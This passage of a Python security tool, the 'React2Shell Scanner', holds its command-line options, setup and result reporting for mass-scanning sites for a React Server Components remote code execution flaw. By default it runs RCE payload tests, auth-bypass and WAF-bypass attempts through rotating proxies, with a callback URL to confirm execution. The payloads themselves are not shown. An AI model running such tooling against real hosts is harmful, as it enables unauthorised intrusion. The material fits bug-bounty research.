Environment Variables:
  PROXY         - Proxy URL (e.g., http://user:pass@p.webshare.io:80)
  CALLBACK_URL  - Webhook URL for RCE verification (e.g., https://webhook.site/xxx)
  NVD_API_KEY   - NVD API key for CVE correlation
        """
    )
    
    # Target input (one required)
    parser.add_argument('-f', '--file',
                       help='File containing list of targets')
    parser.add_argument('-u', '--url',
                       help='Single target URL (like math_poc.py) - alternative to -f')
    parser.add_argument('-o', '--output',
                       help='Output file for results')
    parser.add_argument('--format', choices=['json', 'csv', 'txt'], default='json',
                       help='Output format (default: json)')
    parser.add_argument('--researcher', default='apskis',
                       help='Bug bounty handle for X-Bug-Bounty-Handle header (default: apskis)')
    
    # Proxy settings
    parser.add_argument('--proxy',
                       help='Single proxy URL (e.g., http://user:pass@p.webshare.io:80) - SIMPLEST OPTION')
    parser.add_argument('--proxy-url',
                       help='Single rotating proxy endpoint (e.g., http://user:pass@p.webshare.io:80) - RECOMMENDED')
    parser.add_argument('--proxy-file',
                       help='File containing proxy list (Webshare.io format) - alternative to --proxy-url')
    parser.add_argument('--no-health-check', action='store_true',
                       help='Skip proxy health check (faster startup, only for proxy lists)')
    
    # Performance settings
    parser.add_argument('-t', '--threads', type=int, default=5,
                       help='Number of concurrent threads (default: 5)')
    parser.add_argument('--timeout', type=int, default=20,
                       help='Request timeout in seconds (default: 20, optimized for proxy use)')
    
    # Rate limiting
    parser.add_argument('--delay', type=float, default=1.0,
                       help='Base delay between requests (default: 1.0)')
    parser.add_argument('--no-random-delay', action='store_true',
                       help='Disable random delay variation')

    # Security options
    parser.add_argument('--verify-ssl', action='store_true',
                       help='Enable SSL certificate verification (more secure, may cause connection issues)')
    parser.add_argument('--ca-cert',
                       help='Path to custom CA certificate bundle (PEM file) for internal/corporate domains')

    # Logging options
    parser.add_argument('--log-file',
                       help='Log all output to file (appends to existing file)')

    parser.add_argument('-v', '--verbose', action='store_true',
                       help='Verbose output')

    # Bandwidth optimization options (NEW in v2.17)
    parser.add_argument('--skip-internal', action='store_true', default=True,
                       help='Skip internal domains (.test., .internal., etc.) - enabled by default')
    parser.add_argument('--no-skip-internal', action='store_true',
                       help='Disable skipping internal domains (scan everything)')
    parser.add_argument('--no-cache', action='store_true',
                       help='Disable response caching (not recommended)')

    # CVE correlation options (v2.19: ON by default)
    parser.add_argument('--no-cve-correlation', action='store_true',
                       help='Disable CVE correlation (default: enabled)')
    parser.add_argument('--nvd-api-key',
                       help='NVD API key for CVE lookups (or set NVD_API_KEY env var)')

    # Auth bypass options (NEW in v2.18)
    parser.add_argument('--auth-bypass', action='store_true', default=True,
                       help='Enable auth bypass testing on RSC endpoints (default: enabled)')
    parser.add_argument('--no-auth-bypass', action='store_true',
                       help='Disable auth bypass testing (faster but may miss protected endpoints)')

    # v2.19 - Payload testing options (AGGRESSIVE by default)
    parser.add_argument('--callback',
                       help='Callback URL for RCE verification (or set CALLBACK_URL env var)')
    parser.add_argument('--no-payload-test', action='store_true',
                       help='Disable active RCE payload testing (indicator-only mode)')
    parser.add_argument('--no-waf-bypass', action='store_true',
                       help='Disable WAF bypass attempts (junk data prepending)')
    parser.add_argument('--safe-mode', action='store_true',
                       help='Safe mode: disable ALL active testing (no payloads, no WAF bypass)')
    parser.add_argument('--waf-junk-size', type=int, default=128,
                       help='WAF bypass junk data size in KB (default: 128)')

    args = parser.parse_args()

    # Validate target input - must have either -f or -u
    if not args.file and not args.url:
        parser.error("Either -f/--file or -u/--url is required")
    if args.file and args.url:
        parser.error("Cannot use both -f/--file and -u/--url - choose one")

    # Handle single target mode (-u)
    single_target_mode = False
    temp_file = None
    if args.url:
        single_target_mode = True
        # Create temporary file with single URL
        import tempfile
        temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.txt', delete=False)
        temp_file.write(args.url.strip() + '\n')
        temp_file.close()
        args.file = temp_file.name

    # Set up logging to file if requested
    log_writer = None
    if args.log_file:
        log_writer = LogWriter(args.log_file)
        sys.stdout = log_writer
        print(f"[+] Logging to file: {args.log_file}")

    # Print banner
    print("""
╔═══════════════════════════════════════════════════════════════╗
║       React2Shell Scanner v2.25.0 - UPDATED December 2025      ║
║   AGGRESSIVE MODE • RCE Payloads • OS Fingerprint • WAF Bypass║
╚═══════════════════════════════════════════════════════════════╝
    """)

    print("[!] THREAT ALERT: Active exploitation by APT groups")
    print("[!] Chinese threat actors exploiting since Dec 3, 2025")

    if single_target_mode:
        print(f"[\033[96mSINGLE TARGET MODE\033[0m] Testing: {args.url}")

    if args.safe_mode:
        print("[\033[93mSAFE MODE\033[0m] Active testing disabled - indicator-only scan")
    else:
        print("[\033[91mAGGRESSIVE MODE\033[0m] RCE payload testing ENABLED")

    if args.researcher:
        print(f"[+] Researcher: {args.researcher}")

    # Log local and public IP addresses
    local_ip = get_local_ip()
    print(f"[+] Local IP: {local_ip}")

    # Initialize proxy manager
    proxy_manager = None
    if args.proxy:
        # Single rotating proxy - simplest option
        proxy_manager = ProxyManager(
            proxy_url=args.proxy,
            check_health=False  # No health check needed for rotating endpoint
        )
        print(f"[+] Using rotating proxy: {mask_credentials(args.proxy)}")
    elif args.proxy_url:
        # Use rotating proxy endpoint (easier - recommended)
        proxy_manager = ProxyManager(
            proxy_url=args.proxy_url,
            check_health=False  # No health check needed for rotating endpoint
        )
        print(f"[+] Using rotating proxy endpoint")
    elif args.proxy_file:
        # Use proxy list (backward compatibility)
        proxy_manager = ProxyManager(
            proxy_file=args.proxy_file,
            check_health=not args.no_health_check
        )
        
        if not proxy_manager.proxies and not proxy_manager.rotating_proxy:
            print("[!] No working proxies available. Exiting.")
            return
        
        if proxy_manager.proxies:
            print(f"[+] Using {len(proxy_manager.proxies)} proxies for rotation")
    else:
        print("[*] No proxy specified, running without proxies")
        print("[*] Tip: Use --proxy-url for Webshare.io rotating endpoint (easier)")

    # Get public IP (through proxy if configured)
    proxies = None
    if proxy_manager:
        proxies = {'http': proxy_manager.rotating_proxy, 'https': proxy_manager.rotating_proxy}
    public_ip = get_public_ip(proxies=proxies)
    print(f"[+] Public IP (exit node): {public_ip}")
    
    # Display NVD API key (masked) if set
    nvd_api_key = args.nvd_api_key or os.environ.get('NVD_API_KEY')
    if nvd_api_key:
        masked_nvd_key = mask_api_key(nvd_api_key)
        print(f"[+] Using NVD API key: {masked_nvd_key}")
    else:
        print(f"[*] NVD API key: not set (using local CVE database)")
    
    # Display callback URL if set
    callback_url = args.callback or os.environ.get('CALLBACK_URL')
    if callback_url:
        print(f"[+] Using callback URL: {callback_url}")
    else:
        print(f"[*] Callback URL: not set (use --callback or CALLBACK_URL env var for RCE verification)")
    
    print()

    # Determine skip_internal setting
    skip_internal = not args.no_skip_internal

    # Determine feature settings (v2.19)
    enable_auth_bypass = not args.no_auth_bypass
    enable_payload_test = not args.no_payload_test and not args.safe_mode
    enable_waf_bypass = not args.no_waf_bypass and not args.safe_mode
    enable_cve_correlation = not args.no_cve_correlation

    # Get callback URL from argument or environment (already retrieved above for display)

    # Initialize scanner with v2.19 aggressive options
    scanner = ReactScanner(
        timeout=args.timeout,
        threads=args.threads,
        verbose=args.verbose,
        delay=args.delay,
        random_delay=not args.no_random_delay,
        proxy_manager=proxy_manager,
        verify_ssl=args.verify_ssl,
        ca_cert=args.ca_cert,
        skip_internal=skip_internal,
        enable_cache=not args.no_cache,
        enable_auth_bypass=enable_auth_bypass,
        # v2.19 new options
        enable_payload_test=enable_payload_test,
        enable_waf_bypass=enable_waf_bypass,
        callback_url=callback_url,
        safe_mode=args.safe_mode,
        enable_cve_correlation=enable_cve_correlation,
        researcher=args.researcher
    )

    # Show optimization settings
    print(f"[+] Bandwidth optimization: {'enabled' if not args.no_cache else 'disabled'}")
    print(f"[+] Skip internal domains: {'enabled' if skip_internal else 'disabled'}")
    print(f"[+] Auth bypass testing: {'enabled' if enable_auth_bypass else 'disabled'}")
    # v2.19 new settings
    print(f"[+] RCE payload testing: {'enabled' if enable_payload_test else 'disabled'}")
    print(f"[+] WAF bypass: {'enabled' if enable_waf_bypass else 'disabled'}")
    print(f"[+] CVE correlation: {'enabled' if enable_cve_correlation else 'disabled'}")

    # Show CA cert status
    if args.ca_cert:
        if os.path.exists(args.ca_cert):
            print(f"[+] Using custom CA certificate: {args.ca_cert}")
        else:
            print(f"[!] Warning: CA certificate file not found: {args.ca_cert}")
    
    # Scan targets
    start_time = datetime.now()
    results = scanner.scan_from_file(args.file)
    end_time = datetime.now()
    duration = (end_time - start_time).total_seconds()
    
    # Print summary
    vulnerable = [r for r in results if r.get('vulnerable')]
    high_confidence = [r for r in vulnerable if r.get('confidence') == 'high']
    rce_confirmed = [r for r in results if r.get('rce_confirmed')]  # v2.19
    critical_confidence = [r for r in vulnerable if r.get('confidence') == 'critical']  # v2.19
    waf_protected = [r for r in results if r.get('waf_protection', {}).get('protected')]

    print("\n" + "=" * 60)
    print("SCAN SUMMARY")
    print("=" * 60)
    print(f"Total Targets Scanned: {len(results)}")
    print(f"Total Requests Made: {scanner.request_count}")
    print(f"Scan Duration: {duration:.1f} seconds")
    if results:
        print(f"Average: {duration/len(results):.2f}s per target")
    else:
        print("Average: N/A (no targets scanned)")

    # v2.19 - RCE Confirmed section (most important)
    if rce_confirmed:
        print(f"\n[\033[91m!!! RCE CONFIRMED !!!\033[0m] {len(rce_confirmed)} target(s)")
        for r in rce_confirmed:
            rce_test = r.get('rce_test', {})
            print(f"  • {r['url']}")
            print(f"    Payload: {rce_test.get('payload_used', 'unknown')}")
            print(f"    Endpoint: {rce_test.get('successful_endpoint', 'unknown')}")
            print(f"    OS: {rce_test.get('os_detected', {}).get('os', 'unknown')}")
            if rce_test.get('callback_url'):
                print(f"    Callback: {rce_test.get('callback_url')} - CHECK FOR VERIFICATION!")

    print(f"\nPotentially Vulnerable: {len(vulnerable)}")
    if critical_confidence:
        print(f"  [\033[91m!!! RCE CONFIRMED !!!\033[0m] Critical (RCE): {len(critical_confidence)}")
    print(f"  [\033[91mCRITICAL\033[0m] High Confidence: {len(high_confidence)}")
    print(f"  [\033[93mWARNING\033[0m] Medium Confidence: {len([r for r in vulnerable if r.get('confidence') == 'medium'])}")
    print(f"  [\033[92mINFO\033[0m] Low Confidence: {len([r for r in vulnerable if r.get('confidence') == 'low'])}")
    print(f"\nWAF Protected Sites: {len(waf_protected)}")
    
    if proxy_manager:
        print(f"\nProxy Stats:")
        if proxy_manager.rotating_proxy:
            print(f"  - Type: Rotating endpoint")
            print(f"  - Endpoint: {mask_credentials(proxy_manager.rotating_proxy)}")
        else:
            print(f"  - Active Proxies: {len(proxy_manager.proxies)}")
            print(f"  - Dead Proxies: {len(proxy_manager.dead_proxies)}")

    # Bandwidth optimization stats
    print(f"\nBandwidth Optimization:")
    print(f"  - Skipped (internal domains): {scanner._skipped_internal}")
    print(f"  - Skipped (dead hosts): {scanner._skipped_dead}")
    print(f"  - Cache hits: {scanner._cache_hits}")
    dead_stats = scanner.dead_host_tracker.get_stats()
    print(f"  - Hosts marked dead: {dead_stats['dead_hosts']}")
    print(f"  - Internal hosts detected: {dead_stats['internal_hosts']}")

    # Proxy-blocked vs Application-blocked hosts
    proxy_blocked_count = dead_stats.get('proxy_blocked_hosts', 0)
    app_blocked_count = dead_stats.get('app_blocked_hosts', 0)
    if proxy_blocked_count > 0 or app_blocked_count > 0:
        print(f"\nBlocked Host Analysis:")
        print(f"  - PROXY-BLOCKED (unreachable via proxy): {proxy_blocked_count}")
        print(f"  - APP-BLOCKED (target returned 401/403): {app_blocked_count}")

        # List proxy-blocked hosts if any (these require different approach)
        if proxy_blocked_count > 0:
            proxy_blocked_summary = scanner.dead_host_tracker.get_proxy_blocked_summary()
            print(f"\n  [!] Proxy-Blocked Hosts (try without proxy or different provider):")
            for host, reason in list(proxy_blocked_summary.items())[:10]:  # Show first 10
                print(f"      - {host}: {reason}")
            if proxy_blocked_count > 10:
                print(f"      ... and {proxy_blocked_count - 10} more")

    # Auth bypass stats
    if scanner.enable_auth_bypass:
        print(f"\nAuth Bypass Testing:")
        print(f"  - Total bypass attempts: {scanner._auth_bypass_attempts}")
        print(f"  - Successful bypasses: {scanner._auth_bypass_successes}")
        print(f"  - Auth bypasses blocked: {scanner._auth_bypass_blocks}")
        # Count targets with auth bypass findings
        auth_bypass_targets = [r for r in results if r.get('auth_bypass', {}).get('successful_bypass_count', 0) > 0]
        auth_bypass_with_rsc = [r for r in results if r.get('auth_bypass', {}).get('flight_protocol_on_bypass', False)]
        print(f"  - Targets with bypasses found: {len(auth_bypass_targets)}")
        print(f"  - Targets with RSC via bypass: {len(auth_bypass_with_rsc)}")
    
    # WAF bypass stats
    if scanner.enable_waf_bypass:
        print(f"\nWAF Bypass Testing:")
        print(f"  - WAF bypasses blocked: {scanner._waf_bypass_blocks}")
    
    # WAF fingerprinting summary
    if scanner._detected_wafs:
        print(f"\nWAF Fingerprinting:")
        print(f"  - Unique WAFs detected: {len(scanner._detected_wafs)}")
        print(f"  - WAF types: {', '.join(sorted(scanner._detected_wafs))}")
    
    # Cloud provider fingerprinting summary
    if scanner._detected_cloud_providers:
        print(f"\nCloud Provider Fingerprinting:")
        print(f"  - Unique providers detected: {len(scanner._detected_cloud_providers)}")
        print(f"  - Cloud providers: {', '.join(sorted(scanner._detected_cloud_providers))}")
        
        # Count each provider
        provider_counts = {}
        top_three_count = 0  # AWS, Google Cloud, Azure
        other_count = 0  # All other providers
        
        for result in results:
            cloud_info = result.get('cloud_provider', {})
            if cloud_info.get('provider'):
                provider = cloud_info['provider']
                provider_counts[provider] = provider_counts.get(provider, 0) + 1
                
                # Count top 3 vs others
                if provider in ['AWS', 'Google Cloud', 'Azure']:
                    top_three_count += 1
                else:
                    other_count += 1
        
        if provider_counts:
            print(f"  - Provider counts:")
            # Show top 3 first
            for provider in ['AWS', 'Google Cloud', 'Azure']:
                if provider in provider_counts:
                    print(f"      - {provider}: {provider_counts[provider]}")
            
            # Show other providers
            other_providers = {k: v for k, v in provider_counts.items() 
                              if k not in ['AWS', 'Google Cloud', 'Azure']}
            if other_providers:
                print(f"      - Other providers:")
                for provider, count in sorted(other_providers.items(), key=lambda x: x[1], reverse=True):
                    print(f"        - {provider}: {count}")
            
            # Summary
            if other_count > 0:
                print(f"  - Summary: Top 3 providers: {top_three_count}, Other providers: {other_count}")

    # v2.19 - Payload testing stats
    if scanner.enable_payload_test and scanner.payload_tester:
        pt_stats = scanner.payload_tester.get_stats()
        print(f"\nRCE Payload Testing:")
        print(f"  - RCE confirmed: {pt_stats['rce_confirmed_count']}")
        print(f"  - OS fingerprints: {pt_stats['os_fingerprints']}")
        if pt_stats['successful_payloads']:
            print(f"  - Successful payloads:")
            for host, info in pt_stats['successful_payloads'].items():
                print(f"      • {host}: {info['payload']} @ {info['endpoint']}")

    print("=" * 60)

    if vulnerable:
        print("\nVULNERABLE TARGETS:")
        for result in vulnerable:
            confidence_label = {
                "critical": "[\033[91m!!! RCE CONFIRMED !!!\033[0m]",
                "high": "[\033[91mCRITICAL\033[0m]",
                "medium": "[\033[93mWARNING\033[0m]",
                "low": "[\033[92mINFO\033[0m]"
            }
            label = confidence_label.get(result.get('confidence', 'low'), "[\033[90mUNKNOWN\033[0m]")
            waf = f" [WAF: {result['waf_protection']['waf_type']}]" if result.get('waf_protection', {}).get('protected') else ""
            score = result.get('confidence_score', 0)
            print(f"  {label} {result['url']} (Score: {score}/100){waf}")
            if result.get('assessment_reason'):
                print(f"        {result['assessment_reason']}")
            # Show top scoring factors
            if result.get('score_factors'):
                print(f"        Factors: {'; '.join(result['score_factors'][:2])}")

    # NOT VULNERABLE targets section removed - only show vulnerable targets

    # Save results
    save_results(results, args.format, args.output)

    # CVE Correlation (enabled by default in v2.19)
    if enable_cve_correlation and vulnerable:
        print("\n" + "=" * 60)
        print("CVE CORRELATION")
        print("=" * 60)

        try:
            from cve_correlator import CVECorrelator

            # Get API key from args or environment
            api_key = args.nvd_api_key or os.environ.get('NVD_API_KEY')
            if api_key:
                print("[+] Using NVD API key for enhanced lookups")
            else:
                print("[*] No NVD API key - using local CVE database only")
                print("[*] Set NVD_API_KEY env var for live NVD queries")

            correlator = CVECorrelator(api_key=api_key)
            report = correlator.generate_enriched_report(results, query_nvd=bool(api_key))

            print(f"\nRelated CVEs Found: {len(report['cve_summary'])}")

            if report['cve_summary']:
                for cve in report['cve_summary'][:5]:
                    affected = len(cve.get('affected_targets', []))
                    severity_colors = {
                        'CRITICAL': '\033[91m',
                        'HIGH': '\033[93m',
                        'MEDIUM': '\033[33m',
                        'LOW': '\033[92m'
                    }
                    color = severity_colors.get(cve['severity'], '\033[0m')
                    print(f"  [{color}{cve['severity']}\033[0m] {cve['id']} - {affected} target(s)")
                    print(f"       {cve['description'][:60]}...")

            # Save enriched report
            if args.output:
                enriched_file = args.output.replace('.json', '_enriched.json')
                with open(enriched_file, 'w') as f:
                    json.dump(report, f, indent=2)
                print(f"\n[+] Enriched report saved to: {enriched_file}")

        except ImportError:
            print("[!] CVE correlator module not found - run from React2Shell directory")
        except Exception as e:
            print(f"[!] CVE correlation error: {e}")

        print("=" * 60)

    print(f"\n[✓] Scan completed at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("\n[!] URGENT: Submit findings immediately due to active exploitation")

    # Clean up log file
    if log_writer:
        log_writer.close()
        sys.stdout = log_writer.terminal
        print(f"\n[+] Log saved to: {args.log_file}")

    # Clean up temp file for single target mode
    if single_target_mode and temp_file:
        try:
            os.unlink(temp_file.name)
        except Exception:
            pass


if __name__ == '__main__':
    main()